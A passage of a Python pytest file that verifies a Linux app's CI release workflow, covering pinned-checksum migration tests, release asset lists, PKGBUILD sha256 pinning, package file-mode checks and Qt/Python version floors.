    elif plain not in lines or "--ask" in step:
        return f"does not move {'+'.join(old)} without a question"
    return None


def migration_problems(jobs):
    """migration-test: the published 1.2.2 files (sha256-pinned) move to this release's packages."""
    problems = []
    body = jobs["migration-test"]
    if _image_tag(body) != "archlinux:latest":
        problems.append("migration-test does not run in a pinned archlinux:latest")
    if "    needs: [source, arch-build, hyprland-build]" not in body:
        problems.append("migration-test does not wait for both builds")
    downloads = sorted(re.search(r"(?m)^          name: (\S+)$", step).group(1) for step in _downloads(body))
    if downloads != ["package-arch", "package-hyprland", "source"]:
        problems.append(f"migration-test takes {downloads}, expected the source, the widget and the app")
    steps = _steps(body)
    fetch = [step for step in steps if PUBLISHED_URL in step]
    if len(fetch) != 1:
        problems.append("migration-test does not fetch the published files in one step")
        return problems
    joined = re.sub(r"\\\n\s*", " ", fetch[0])
    curl = re.findall(r"(?m)^\s*curl ([^\n]*)$", joined)
    if len(curl) != 1 or not all(flag in curl[0].split() for flag in (
            "--proto", "'=https'", "--proto-redir", "--fail", "--max-filesize")):
        problems.append("migration-test fetches without https-only, --fail and a size cap")
    for name, digest in PUBLISHED_122.items():
        if name not in joined:
            problems.append(f"migration-test does not fetch {name}")
        if not re.search(rf"(?m)^\s*{digest}  /tmp/old/{re.escape(name)}$", fetch[0]):
            problems.append(f"migration-test does not pin {name}")
    if SHA256_CHECK not in fetch[0]:
        problems.append("migration-test does not check the published files")
    if steps.index(fetch[0]) > min((n for n, step in enumerate(steps) if "pacman -U" in step), default=len(steps)):
        problems.append("migration-test installs a published file before checking it")
    for old, new, question in ((("app",), "/tmp/app/$APP_FILE", False),
                               (("helper", "widget"), "/tmp/package/$PACKAGE_FILE", True),
                               (("widget", "app"), "/tmp/app/$APP_FILE", True)):
        problem = _migration_scenario(steps, old, new, question)
        if problem:
            problems.append(f"migration-test {problem}")
    if len(re.findall(re.escape(ASK), body)) != 2:
        problems.append("migration-test answers with --ask=4 other than in the two scenarios with a question")
    for check in ('check-install.sh" --helper-only --package hearthwire-hyprland "$VERSION"',
                  'check-install.sh" "$VERSION"', 'check-install.sh" --package hearthwire-hyprland "$VERSION"'):
        if check not in body:
            arguments = check.split('"', 1)[1].strip()
            problems.append(f"migration-test does not run {arguments}")
    return problems


def test_the_move_from_the_published_1_2_2_files_is_tested_with_the_pinned_answer():
    assert migration_problems(_workflow_jobs()) == []


MIGRATION_MUTATIONS = [
    (PUBLISHED_122["hearthwire-1.2.2-1-any.pkg.tar.zst"], "0" * 64,
     "migration-test does not pin hearthwire-1.2.2-1-any.pkg.tar.zst"),
    ("--proto '=https' ", "", "migration-test fetches without https-only, --fail and a size cap"),
    (" --fail ", " ", "migration-test fetches without https-only, --fail and a size cap"),
    ("sha256sum --check --strict - <<", "cat <<", "migration-test does not check the published files"),
    (f"{ASK}\"/tmp/package/$PACKAGE_FILE\"", "pacman -U --noconfirm \"/tmp/package/$PACKAGE_FILE\"",
     "migration-test does not pin the --ask=4 answer for helper+widget -> /tmp/package/$PACKAGE_FILE"),
    ("if refused=$(pacman -U --noconfirm \"/tmp/app/$APP_FILE\" 2>&1); then", "if false; then",
     "migration-test does not pin the --ask=4 answer for widget+app -> /tmp/app/$APP_FILE"),
    # Review L1 / audit I2: any failure is not enough, it must be pacman's exact question.
    (CONFLICT_LINES[("helper", "widget")], "are in conflict",
     "migration-test does not check pacman's exact question for helper+widget -> /tmp/package/$PACKAGE_FILE"),
    ("Remove hearthwire? [y/N]", "Remove hearthwire?",
     "migration-test does not check pacman's exact question for widget+app -> /tmp/app/$APP_FILE"),
    ('*) echo "::error::pacman refused the new app for another reason"; exit 1 ;;', "*) ;;",
     "migration-test does not check pacman's exact question for widget+app -> /tmp/app/$APP_FILE"),
    ('[ "$(pacman -Q hearthwire-hyprland)" = "hearthwire-hyprland 1.2.2-1" ] || exit 1\n', "",
     "migration-test does not prove hearthwire-hyprland 1.2.2-1 stays after the refusal"),
    ('[ "$(pacman -Q hearthwire-helper)" = "hearthwire-helper 1.2.2-1" ] || exit 1\n', "",
     "migration-test does not prove hearthwire-helper 1.2.2-1 stays after the refusal"),
    (f"pacman -U --noconfirm {OLD['widget']} {OLD['app']}\n", f"pacman -U --noconfirm {OLD['app']}\n",
     "migration-test installs widget+app 1.2.2 in one transaction 0 times"),
    (f"pacman -U --noconfirm \"/tmp/app/$APP_FILE\"\n", f"{ASK}\"/tmp/app/$APP_FILE\"\n",
     "migration-test does not move app without a question"),
    ('check-install.sh" "$VERSION"', 'check-install.sh" --helper-only "$VERSION"',
     "migration-test does not run \"$VERSION\""),
]


@pytest.mark.parametrize("old, new, problem", MIGRATION_MUTATIONS)
def test_proof_a_migration_test_off_the_plan_is_caught(old, new, problem):
    jobs = _workflow_jobs()
    mutated = jobs["migration-test"].replace(old, new)
    assert mutated != jobs["migration-test"]
    assert problem in migration_problems(dict(jobs, **{"migration-test": mutated}))


def test_the_readme_goes_back_to_1_1_0_with_the_app_and_with_only_the_widget():
    # Review L4: the app package must go first (1.1.0 had no app); a widget-only
    # install downgrades in place with a plain pacman -U of the 1.1.0 file.
    readme = README.read_text(encoding="utf-8")
    back = readme[readme.index("**Going back to 1.1.0**"):readme.index("### Uninstall")]
    assert "`sudo pacman -R hearthwire-hyprland`" in back
    widget = back[back.index("With only the widget"):]
    assert "1.1.0 `hearthwire` file directly with\n  `sudo pacman -U`" in widget
    assert "--noconfirm" not in back and "--ask" not in back


def test_the_readme_quotes_the_questions_the_migration_test_checks():
    # Review L1: the README tells users to answer y to these exact lines.
    readme = README.read_text(encoding="utf-8")
    version = _pyproject_version()
    for line in CONFLICT_LINES.values():
        assert line.replace("$VERSION", version) in readme, line


# The release assets (plan 017 section 2, plus the app package since plan 025, without the helper
# package since plan 027): canonical names for what each job lists.
RELEASE_ASSETS = ["widget", "rpm", "deb", "app", "tarball", "PKGBUILD-hearthwire", "PKGBUILD-hearthwire-hyprland"]
ASSET_NAMES = {
    "$ARCH_FILE": "widget", "${{ needs.arch-build.outputs.file }}": "widget",
    "$FEDORA_FILE": "rpm", "${{ needs.fedora-build.outputs.file }}": "rpm",
    "$UBUNTU_FILE": "deb", "${{ needs.ubuntu-build.outputs.file }}": "deb",
    "$APP_FILE": "app", "${{ needs.hyprland-build.outputs.file }}": "app",
    "hearthwire-$VERSION.tar.gz": "tarball", "hearthwire-${{ needs.source.outputs.version }}.tar.gz": "tarball",
}


def _canonical(names):
    return [ASSET_NAMES.get(name, name) for name in names]


def _listed_problems(what, found, expected):
    problems = [f"{what} misses {name}" for name in expected if name not in found]
    problems += [f"{what} has {name} too" for name in found if name not in expected]
    if len(found) != len(set(found)):
        problems.append(f"{what} names a file twice")
    return problems


def release_asset_problems(jobs):
    """SHA256SUMS, the attestation and the draft hold exactly the release assets, the app package included."""
    problems = []
    for job in ("verify", "publish"):
        joined = re.sub(r"\\\n\s*", " ", jobs[job])
        sums = re.findall(r"sha256sum -- (.+?) > SHA256SUMS", joined)
        if len(sums) != 1:
            problems.append(f"{job}: SHA256SUMS is not written exactly once")
        else:
            problems += _listed_problems(f"{job}: SHA256SUMS", _canonical(shlex.split(sums[0])), RELEASE_ASSETS)
        if not re.search(r"(?m)^    needs: \[[^]]*\bhyprland-build\b", jobs[job]):
            problems.append(f"{job}: does not wait for the app build")
        if '[ "${#files[@]}" -eq 7 ] || exit 1' not in jobs[job]:
            problems.append(f"{job}: does not insist on exactly the release files")
    joined = re.sub(r"\\\n\s*", " ", jobs["publish"])
    create = re.findall(re.escape(RELEASE_CLI) + r" create ([^\n]*)", joined)
    attached = [token.removeprefix("./") for token in shlex.split(create[0]) if token.startswith("./")
                or token == "SHA256SUMS"] if len(create) == 1 else []
    problems += _listed_problems("the draft", _canonical(attached), RELEASE_ASSETS + ["SHA256SUMS"])
    attest = [step for step in _steps(jobs["publish"]) if "uses: actions/attest-build-provenance@" in step]
    subjects = re.findall(r"(?m)^            \$\{\{ runner\.temp \}\}/release/(.+?)\s*$", attest[0]) if attest else []
    problems += _listed_problems("the attestation", _canonical(subjects), RELEASE_ASSETS + ["SHA256SUMS"])
    return problems


def test_the_release_holds_exactly_the_planned_assets_all_summed_and_attested():
    assert release_asset_problems(_workflow_jobs()) == []


def test_proof_a_release_asset_off_the_plan_is_caught():
    jobs = _workflow_jobs()
    publish = jobs["publish"]
    # Plan 025: the app package is a release asset like the others.
    no_app = dict(jobs, publish=publish.replace(' "./$APP_FILE" ', " "))
    assert no_app["publish"] != publish
    assert release_asset_problems(no_app) == ["the draft misses app"]
    unsummed_app = dict(jobs, publish=publish.replace(' "$APP_FILE" \\\n', " \\\n", 1))
    assert unsummed_app["publish"] != publish
    assert release_asset_problems(unsummed_app) == ["publish: SHA256SUMS misses app"]
    unattested_app = dict(jobs, publish=publish.replace(
        "            ${{ runner.temp }}/release/${{ needs.hyprland-build.outputs.file }}\n", ""))
    assert release_asset_problems(unattested_app) == ["the attestation misses app"]
    no_wait = dict(jobs, verify=jobs["verify"].replace(" hyprland-build,", "", 1))
    assert release_asset_problems(no_wait) == ["verify: does not wait for the app build"]
    unsummed = dict(jobs, verify=jobs["verify"].replace(' "hearthwire-$VERSION.tar.gz" PKGBUILD-hearthwire ',
                                                        " PKGBUILD-hearthwire ", 1))
    assert unsummed["verify"] != jobs["verify"]
    assert release_asset_problems(unsummed) == ["verify: SHA256SUMS misses tarball"]
    unattached = dict(jobs, publish=publish.replace(" ./PKGBUILD-hearthwire-hyprland ", " "))
    assert release_asset_problems(unattached) == ["the draft misses PKGBUILD-hearthwire-hyprland"]
    unattested = dict(jobs, publish=publish.replace(
        "            ${{ runner.temp }}/release/hearthwire-${{ needs.source.outputs.version }}.tar.gz\n", ""))
    assert release_asset_problems(unattested) == ["the attestation misses tarball"]
    twice = dict(jobs, publish=publish.replace(' "./$ARCH_FILE" ', ' "./$ARCH_FILE" "./$ARCH_FILE" '))
    assert release_asset_problems(twice) == ["the draft names a file twice"]
    loose = dict(jobs, verify=jobs["verify"].replace('[ "${#files[@]}" -eq 7 ] || exit 1', "true"))
    assert release_asset_problems(loose) == ["verify: does not insist on exactly the release files"]
    eight = dict(jobs, publish=publish.replace('[ "${#files[@]}" -eq 7 ] || exit 1', '[ "${#files[@]}" -eq 8 ] || exit 1'))
    assert release_asset_problems(eight) == ["publish: does not insist on exactly the release files"]
    # Plan 027: the 1.2 helper package back in the draft is off the plan.
    helper = dict(jobs, publish=publish.replace(' "./$ARCH_FILE" ', ' "./$HELPER_FILE" "./$ARCH_FILE" '))
    assert release_asset_problems(helper) == ["the draft has $HELPER_FILE too"]


VERIFY_ASSEMBLE = ("verify", "Check the packages against the build outputs and write SHA256SUMS")
PUBLISH_ASSEMBLE = ("publish", "Check every file against the build outputs and write SHA256SUMS")
SKIP_LINE = b"sha256sums=('SKIP')\n"
WIDGET_RECIPE = b"# the widget PKGBUILD\npkgname=hearthwire\nsource=(\"$pkgname-$pkgver.tar.gz\")\n" + SKIP_LINE
APP_RECIPE = b"# the app PKGBUILD\npkgname=hearthwire-hyprland\nsource=(\"hearthwire-$pkgver.tar.gz\")\n" + SKIP_LINE + b"\nbuild() {\n  :\n}\n"
PACKAGES = {"arch": ("ARCH", "hearthwire-1.2.1-1-any.pkg.tar.zst", b"widget package"),
            "fedora": ("FEDORA", "hearthwire-1.2.1-1.fc44.noarch.rpm", b"rpm"),
            "ubuntu": ("UBUNTU", "hearthwire_1.2.1-1_all.deb", b"deb"),
            "hyprland": ("APP", "hearthwire-hyprland-1.2.1-1-x86_64.pkg.tar.zst", b"app package")}


def _source_tarball(path, members):
    """A hearthwire-1.2.1.tar.gz with MEMBERS {name under the top folder: bytes, or a str for a symlink target}."""
    with tarfile.open(path, "w:gz") as archive:
        for name, data in members.items():
            info = tarfile.TarInfo(f"hearthwire-1.2.1/{name}")
            if isinstance(data, str):
                info.type, info.linkname = tarfile.SYMTYPE, data
                archive.addfile(info)
            else:
                info.size = len(data)
                archive.addfile(info, io.BytesIO(data))


def _assemble(tmp_path, job_step, members=None, extra=None, wrong=None, stray=False):
    """Stage $RUNNER_TEMP as the downloads leave it and run verify's or publish's assembly step."""
    temp = tmp_path / "runner"
    env = {"RUNNER_TEMP": str(temp), "VERSION": "1.2.1"}
    for folder, (prefix, name, data) in PACKAGES.items():
        (temp / folder).mkdir(parents=True)
        (temp / folder / name).write_bytes(data)
        env[f"{prefix}_FILE"] = name
        env[f"{prefix}_SHA256"] = _sha256(b"not it" if wrong == folder else data)
    (temp / "source").mkdir()
    tarball = temp / "source" / "hearthwire-1.2.1.tar.gz"
    _source_tarball(tarball, members if members is not None else {
        "packaging/arch/PKGBUILD": WIDGET_RECIPE, "packaging/arch-hyprland/PKGBUILD": APP_RECIPE,
        "packaging/RELEASE_NOTES-1.2.1.md": b"notes\n"})
    env["SOURCE_SHA256"] = _sha256(tarball.read_bytes())
    for folder, name in (extra or {}).items():
        (temp / folder / name).write_bytes(b"extra")
    if stray:
        (temp / "release").mkdir()
        (temp / "release" / ".stray").write_bytes(b"x")
    completed = _run_script(_run_block(_step(*job_step)), env)
    return completed.returncode, temp / "release", tarball.read_bytes() if tarball.exists() else None


@pytest.mark.parametrize("job_step", [VERIFY_ASSEMBLE, PUBLISH_ASSEMBLE], ids=["verify", "publish"])
def test_the_release_folder_holds_exactly_the_assets_and_their_sums(tmp_path, job_step):
    status, release, _ = _assemble(tmp_path, job_step)
    assert status == 0
    tarball = (release / "hearthwire-1.2.1.tar.gz").read_bytes()
    # The asset PKGBUILDs: the SKIP line, and only it, now holds the tarball's sha256.
    pinned = f"sha256sums=('{hashlib.sha256(tarball).hexdigest()}')\n".encode()
    expected = {"hearthwire-1.2.1-1-any.pkg.tar.zst": b"widget package",
                "hearthwire-1.2.1-1.fc44.noarch.rpm": b"rpm", "hearthwire_1.2.1-1_all.deb": b"deb",
                "hearthwire-hyprland-1.2.1-1-x86_64.pkg.tar.zst": b"app package",
                "hearthwire-1.2.1.tar.gz": tarball,
                "PKGBUILD-hearthwire": b"# the widget PKGBUILD\npkgname=hearthwire\n"
                                       b"source=(\"$pkgname-$pkgver.tar.gz\")\n" + pinned,
                "PKGBUILD-hearthwire-hyprland": b"# the app PKGBUILD\npkgname=hearthwire-hyprland\n"
                                                b"source=(\"hearthwire-$pkgver.tar.gz\")\n" + pinned
                                                + b"\nbuild() {\n  :\n}\n"}
    assert sorted(path.name for path in release.iterdir()) == sorted([*expected, "SHA256SUMS"])
    for name, data in expected.items():
        assert (release / name).read_bytes() == data, name
    sums = (release / "SHA256SUMS").read_text(encoding="utf-8").splitlines()
    assert sorted(sums) == sorted(f"{_sha256(data)}  {name}" for name, data in expected.items())
    assert (release / "PKGBUILD-hearthwire").stat().st_mode & 0o777 == 0o644
    if job_step is PUBLISH_ASSEMBLE:
        notes = tmp_path / "runner" / "source" / "hearthwire-1.2.1" / "packaging" / "RELEASE_NOTES-1.2.1.md"
        assert notes.read_bytes() == b"notes\n"


ASSEMBLY_FAILURES = {
    "the app package next to the widget": {"extra": {"arch": "hearthwire-hyprland-1.2.1-1-x86_64.pkg.tar.zst"}},
    "the 1.2 helper package next to the widget": {"extra": {"arch": "hearthwire-helper-1.2.1-1-any.pkg.tar.zst"}},
    "a second widget package": {"extra": {"arch": "hearthwire-1.2.1-2-any.pkg.tar.zst"}},
    "a wrong widget sha256": {"wrong": "arch"},
    "a wrong deb sha256": {"wrong": "ubuntu"},
    "a wrong app sha256": {"wrong": "hyprland"},
    "a second app package": {"extra": {"hyprland": "hearthwire-hyprland-1.2.1-2-x86_64.pkg.tar.zst"}},
    "a stray file in the release folder": {"stray": True},
    "no app PKGBUILD in the tarball": {"members": {"packaging/arch/PKGBUILD": WIDGET_RECIPE,
                                                    "packaging/RELEASE_NOTES-1.2.1.md": b"n"}},
    "the app PKGBUILD a symlink": {"members": {"packaging/arch/PKGBUILD": WIDGET_RECIPE,
                                               "packaging/arch-hyprland/PKGBUILD": "../arch/PKGBUILD",
                                               "packaging/RELEASE_NOTES-1.2.1.md": b"n"}},
    # S-L1: the SKIP line must be there exactly once, as a whole line, to be pinned.
    "no SKIP line in the app PKGBUILD": {"members": {
        "packaging/arch/PKGBUILD": WIDGET_RECIPE,
        "packaging/arch-hyprland/PKGBUILD": APP_RECIPE.replace(SKIP_LINE, b""),
        "packaging/RELEASE_NOTES-1.2.1.md": b"n"}},
    "two SKIP lines in the widget PKGBUILD": {"members": {
        "packaging/arch/PKGBUILD": WIDGET_RECIPE + SKIP_LINE,
        "packaging/arch-hyprland/PKGBUILD": APP_RECIPE,
        "packaging/RELEASE_NOTES-1.2.1.md": b"n"}},
    "an indented SKIP line only": {"members": {
        "packaging/arch/PKGBUILD": WIDGET_RECIPE.replace(SKIP_LINE, b"  " + SKIP_LINE),
        "packaging/arch-hyprland/PKGBUILD": APP_RECIPE,
        "packaging/RELEASE_NOTES-1.2.1.md": b"n"}},
}


@pytest.mark.parametrize("job_step", [VERIFY_ASSEMBLE, PUBLISH_ASSEMBLE], ids=["verify", "publish"])
@pytest.mark.parametrize("case", sorted(ASSEMBLY_FAILURES))
def test_proof_the_release_folder_refuses_anything_off_the_plan(tmp_path, job_step, case):
    status, release, _ = _assemble(tmp_path, job_step, **ASSEMBLY_FAILURES[case])
    assert status != 0
    assert not (release / "SHA256SUMS").exists()


def test_the_repository_pkgbuilds_keep_exactly_one_skip_line():
    # The release pins this one line in the asset copies; any other shape fails the release.
    for path in PKGBUILDS:
        lines = path.read_text(encoding="utf-8").splitlines()
        assert lines.count("sha256sums=('SKIP')") == 1, path


def test_the_pinned_asset_rejects_another_tarball_sum(tmp_path):
    # The pinned value is the tarball's, not a constant: another tarball gives another line.
    _, release, _ = _assemble(tmp_path / "one", VERIFY_ASSEMBLE)
    _, release_two, _ = _assemble(tmp_path / "two", VERIFY_ASSEMBLE, members={
        "packaging/arch/PKGBUILD": WIDGET_RECIPE, "packaging/arch-hyprland/PKGBUILD": APP_RECIPE,
        "packaging/RELEASE_NOTES-1.2.1.md": b"other notes\n"})
    for name in ("PKGBUILD-hearthwire", "PKGBUILD-hearthwire-hyprland"):
        one, two = (release / name).read_bytes(), (release_two / name).read_bytes()
        assert one != two
        for folder, data in ((release, one), (release_two, two)):
            tarball = (folder / "hearthwire-1.2.1.tar.gz").read_bytes()
            assert f"sha256sums=('{hashlib.sha256(tarball).hexdigest()}')".encode() in data
            assert b"'SKIP'" not in data


# --- task 017 F1: package modes (S-I4) and the protected release environment ------------------------

MODES_STEP = "Check the modes inside the packages"
BSDTAR = shutil.which("bsdtar", path="/usr/bin:/bin")
SAFE_ENTRIES = [(".PKGINFO", 0o644, tarfile.REGTYPE), ("usr/", 0o755, tarfile.DIRTYPE),
                ("usr/bin/", 0o755, tarfile.DIRTYPE), ("usr/bin/hearthwire", 0o755, tarfile.REGTYPE),
                ("usr/share/", 0o755, tarfile.DIRTYPE), ("usr/share/a.txt", 0o644, tarfile.REGTYPE),
                ("usr/bin/link", 0o777, tarfile.SYMTYPE), ("usr/share/b.txt", 0o644, tarfile.LNKTYPE)]


def _package(path, entries):
    """A tar with ENTRIES [(name, mode, type)]; bsdtar reads it whatever its extension says."""
    with tarfile.open(path, "w") as archive:
        for name, mode, kind in entries:
            info = tarfile.TarInfo(name)
            info.mode, info.type = mode, kind
            if kind == tarfile.SYMTYPE:
                info.linkname = "hearthwire"
            elif kind == tarfile.LNKTYPE:
                info.linkname = "usr/share/a.txt"
            archive.addfile(info, io.BytesIO(b"") if kind == tarfile.REGTYPE else None)


def _check_modes(tmp_path, job, packages):
    if BSDTAR is None:
        pytest.skip("no bsdtar")
    build = tmp_path / "build"
    build.mkdir()
    for name, entries in packages.items():
        _package(build / name, entries)
    return _run_script(_run_block(_step(job, MODES_STEP)), {}, replace=[("/build", str(build))])


@pytest.mark.parametrize("job", ["arch-build", "hyprland-build"])
def test_the_builds_accept_packages_with_safe_modes(tmp_path, job):
    completed = _check_modes(tmp_path, job, {HELPER_PKG: SAFE_ENTRIES, WIDGET_PKG: SAFE_ENTRIES})
    assert completed.returncode == 0, completed.stdout + completed.stderr


def test_both_builds_check_the_modes_with_the_same_script():
    assert _run_block(_step("arch-build", MODES_STEP)) == _run_block(_step("hyprland-build", MODES_STEP))
    # After the record step (which fixes the set of packages), before the upload.
    for job in ("arch-build", "hyprland-build"):
        names = [step.split("\n", 1)[0] for step in _steps(_workflow_jobs()[job])]
        modes = names.index(f"name: {MODES_STEP}")
        assert names[modes - 1].startswith("name: Record the package")
        assert names[modes + 1].startswith("name: Keep the")


UNSAFE_ENTRIES = {
    "group-writable file": ("usr/share/c.txt", 0o664, tarfile.REGTYPE),
    "world-writable file": ("usr/share/c.txt", 0o646, tarfile.REGTYPE),
    "group-writable folder": ("usr/lib/", 0o775, tarfile.DIRTYPE),
    "world-writable folder": ("usr/lib/", 0o757, tarfile.DIRTYPE),
    "set-uid": ("usr/bin/c", 0o4755, tarfile.REGTYPE),
    "set-gid": ("usr/bin/c", 0o2755, tarfile.REGTYPE),
    "set-uid without x": ("usr/bin/c", 0o4644, tarfile.REGTYPE),
}


@pytest.mark.parametrize("job", ["arch-build", "hyprland-build"])
@pytest.mark.parametrize("case", sorted(UNSAFE_ENTRIES))
def test_proof_the_builds_refuse_an_unsafe_mode(tmp_path, job, case):
    entry = UNSAFE_ENTRIES[case]
    completed = _check_modes(tmp_path, job, {HELPER_PKG: SAFE_ENTRIES, WIDGET_PKG: [*SAFE_ENTRIES, entry]})
    assert completed.returncode != 0
    assert "unsafe mode: " in completed.stdout and entry[0] in completed.stdout


@pytest.mark.parametrize("job", ["arch-build", "hyprland-build"])
def test_proof_the_builds_refuse_an_empty_or_unreadable_package(tmp_path, job):
    if BSDTAR is None:
        pytest.skip("no bsdtar")
    build = tmp_path / "build"
    build.mkdir()
    (build / HELPER_PKG).write_bytes(b"not an archive")
    completed = _run_script(_run_block(_step(job, MODES_STEP)), {}, replace=[("/build", str(build))])
    assert completed.returncode != 0
    empty = tmp_path / "empty"
    empty.mkdir()
    completed = _run_script(_run_block(_step(job, MODES_STEP)), {}, replace=[("/build", str(empty))])
    assert completed.returncode != 0


# --- task 025 M1: the Qt minor and the Python folder the prebuilt app needs ----------------------

VERSIONS_STEP = "Check the Qt and Python versions the app needs"
READELF = shutil.which("readelf", path="/usr/bin:/bin")


def elf_needing(needs):
    """A minimal ELF64 file whose version needs (.gnu.version_r) are NEEDS {library: [version names]}.

    Only what ``readelf --version-info`` reads: the header, .dynstr, the
    version needs and the section names. Its output then shows, as for a
    real Qt program, ``Name: Qt_6.12  Flags: none  Version: 2``.
    """
    strings = bytearray(b"\0")

    def string(name):
        strings.extend(name.encode() + b"\0")
        return len(strings) - len(name) - 1

    verneed, index, libraries = b"", 2, list(needs.items())
    for number, (library, versions) in enumerate(libraries):
        following = 0 if number == len(libraries) - 1 else 16 + 16 * len(versions)
        verneed += struct.pack("<HHIII", 1, len(versions), string(library), 16, following)
        for position, version in enumerate(versions):
            verneed += struct.pack("<IHHII", 0, 0, index, string(version),
                                   0 if position == len(versions) - 1 else 16)
            index += 1
    names = b"\0.dynstr\0.gnu.version_r\0.shstrtab\0"
    data, offsets = b"", []
    for blob in (bytes(strings), verneed, names):
        data += b"\0" * (-(64 + len(data)) % 8)
        offsets.append(64 + len(data))
        data += blob
    data += b"\0" * (-(64 + len(data)) % 8)
    header = b"\x7fELF" + bytes([2, 1, 1, 0]) + b"\0" * 8
    header += struct.pack("<HHIQQQIHHHHHH", 3, 62, 1, 0, 0, 64 + len(data), 0, 64, 0, 0, 64, 4, 3)

    def section(name, kind, number, size, link=0, info=0):
        return struct.pack("<IIQQQQIIQQ", name, kind, 2, 0, offsets[number], size, link, info, 8, 0)
    sections = b"\0" * 64 + section(1, 3, 0, len(strings)) \
        + section(9, 0x6FFFFFFE, 1, len(verneed), link=1, info=len(libraries)) + section(24, 3, 2, len(names))
    return header + data + sections


def _floors():
    variables = read_pkgbuild(APP_PKGBUILD.read_text(encoding="utf-8"))["variables"]
    return variables["_qtmin"], variables["_pymin"]


def _qt(minor, *more):
    """The version needs of a Qt program built with Qt 6.MINOR (as readelf shows Dolphin's)."""
    return {"libQt6Core.so.6": [f"Qt_6.{minor}", "Qt_6"], "libQt6Gui.so.6": ["Qt_6", *more],
            "libc.so.6": ["GLIBC_2.34"]}


def _check_versions(tmp_path, files, pkgbuild=None, packages=1):
    """Run hyprland-build's versions step on a /build holding the real PKGBUILD and a package of FILES."""
    if READELF is None or BSDTAR is None:
        pytest.skip("no readelf or bsdtar")
    build = tmp_path / "build"
    build.mkdir()
    (build / "PKGBUILD").write_text(pkgbuild or APP_PKGBUILD.read_text(encoding="utf-8"), encoding="utf-8")
    for number in range(packages):
        with tarfile.open(build / f"hearthwire-hyprland-1.2.2-{number + 1}-x86_64.pkg.tar.zst", "w") as archive:
            for name, data in files.items():
                info = tarfile.TarInfo(name)
                info.mode, info.size = 0o755, len(data)
                archive.addfile(info, io.BytesIO(data))
    scratch = tmp_path / "scratch"
    scratch.mkdir()
    return _run_script(_run_block(_step("hyprland-build", VERSIONS_STEP)), {"TMPDIR": str(scratch)},
                       replace=[("/build", str(build))])


def _app_files(app, askpass=None, python=None):
    qtmin, pymin = _floors()
    return {".PKGINFO": b"pkgname = hearthwire-hyprland\n",
            "usr/bin/hearthwire-hyprland": elf_needing(app),
            "usr/lib/hearthwire-hyprland/hearthwire-askpass": elf_needing(askpass or _qt(qtmin.split(".")[1])),
            f"usr/lib/python{python or pymin}/site-packages/hearthwire/__init__.py": b"",
            "usr/share/doc/hearthwire-hyprland/README.md": b"# Hearthwire\n"}


def test_the_floors_are_what_the_release_built_with():
    # Task 025 review M1: Arch's Qt 6.12 and Python 3.14 at the 1.2.2 build.
    assert _floors() == ("6.12", "3.14")


def test_the_app_build_accepts_a_binary_built_with_the_qt_floor(tmp_path):
    minor = int(_floors()[0].split(".")[1])
    completed = _check_versions(tmp_path, _app_files(_qt(minor), askpass=_qt(minor - 1)))
    assert completed.returncode == 0, completed.stdout + completed.stderr
    assert f"usr/bin/hearthwire-hyprland needs Qt 6.{minor}" in completed.stdout


@pytest.mark.parametrize("which", ["app", "askpass"])
def test_proof_the_app_build_refuses_a_binary_that_needs_a_newer_qt(tmp_path, which):
    minor = int(_floors()[0].split(".")[1])
    newer = {which: _qt(minor + 1)}
    completed = _check_versions(tmp_path, _app_files(newer.get("app", _qt(minor)), askpass=newer.get("askpass")))
    assert completed.returncode != 0
    assert f"needs Qt 6.{minor + 1}, newer than _qtmin 6.{minor}" in completed.stdout


def test_proof_the_app_build_refuses_a_newer_qt_in_any_library(tmp_path):
    minor = int(_floors()[0].split(".")[1])
    files = _app_files(_qt(minor))
    files["usr/lib/hearthwire-hyprland/libextra.so"] = elf_needing({"libQt6Core.so.6": [f"Qt_6.{minor + 3}"]})
    completed = _check_versions(tmp_path, files)
    assert completed.returncode != 0
    assert f"usr/lib/hearthwire-hyprland/libextra.so needs Qt 6.{minor + 3}" in completed.stdout


@pytest.mark.parametrize("case", ["no Qt_6.N", "no binary", "not an ELF file"])
def test_proof_the_app_build_refuses_when_it_finds_no_qt_version(tmp_path, case):
    files = _app_files({"libQt6Core.so.6": ["Qt_6"], "libc.so.6": ["GLIBC_2.34"]})
    if case == "no binary":
        del files["usr/bin/hearthwire-hyprland"]
    elif case == "not an ELF file":
        files["usr/bin/hearthwire-hyprland"] = b"#!/bin/sh\n"
    completed = _check_versions(tmp_path, files)
    assert completed.returncode != 0


def test_proof_the_app_build_refuses_a_helper_in_another_python_folder(tmp_path):
    minor = _floors()[0].split(".")[1]
    completed = _check_versions(tmp_path, _app_files(_qt(minor), python="3.15"))
    assert completed.returncode != 0
    assert "_pymin" in completed.stdout


def test_proof_the_app_build_refuses_a_second_python_folder(tmp_path):
    files = _app_files(_qt(_floors()[0].split(".")[1]))
    files["usr/lib/python3.15/site-packages/hearthwire/__init__.py"] = b""
    completed = _check_versions(tmp_path, files)
    assert completed.returncode != 0
    assert "_pymin" in completed.stdout


@pytest.mark.parametrize("old, new", [("_qtmin=6.12\n", ""), ("_qtmin=6.12\n", "_qtmin=6.x\n"),
                                      ("_qtmin=6.12\n", "_qtmin='6.12'\n"), ("_qtmin=6.12\n", "_qtmin=7.12\n"),
                                      ("_pymin=3.14\n", ""), ("_pymin=3.14\n", "_pymin=3.14.1\n")])
def test_proof_the_app_build_refuses_unreadable_floors(tmp_path, old, new):
    text = APP_PKGBUILD.read_text(encoding="utf-8")
    assert text.count(old) == 1, f"proof fixture out of date: {old!r}"
    minor = _floors()[0].split(".")[1]
    completed = _check_versions(tmp_path, _app_files(_qt(minor)), pkgbuild=text.replace(old, new))
    assert completed.returncode != 0


@pytest.mark.parametrize("packages", [0, 2])
def test_proof_the_app_build_checks_exactly_one_package(tmp_path, packages):
    files = _app_files(_qt(_floors()[0].split(".")[1]))
    assert _check_versions(tmp_path, files, packages=packages).returncode != 0


def test_the_docs_name_the_qt_floor_and_update_before_installing():
    # Review M1: an older Qt refuses the prebuilt package, so the docs name
    # the floor and update the system before `pacman -U`.
    qtmin = _floors()[0]
    readme = README.read_text(encoding="utf-8")
    notes = (PACKAGING / f"RELEASE_NOTES-{_pyproject_version()}.md").read_text(encoding="utf-8")
    app = readme[readme.index("## Hyprland / Omarchy app"):readme.index("### Uninstall")]
    # The CMake project still builds with 6.8; the requirement is the package's.
    assert "Hyprland, Qt 6.8 or newer" not in readme
    assert f"Hyprland, Qt {qtmin} or newer" in app and f"Qt {qtmin} or newer" in notes
    install = app[app.index("### Install"):app.index("### Check the download")]
    # Omarchy's pacman guard refuses a direct -Syu, so Omarchy gets
    # `omarchy update` and the other Arch systems get -Syu, both before -U.
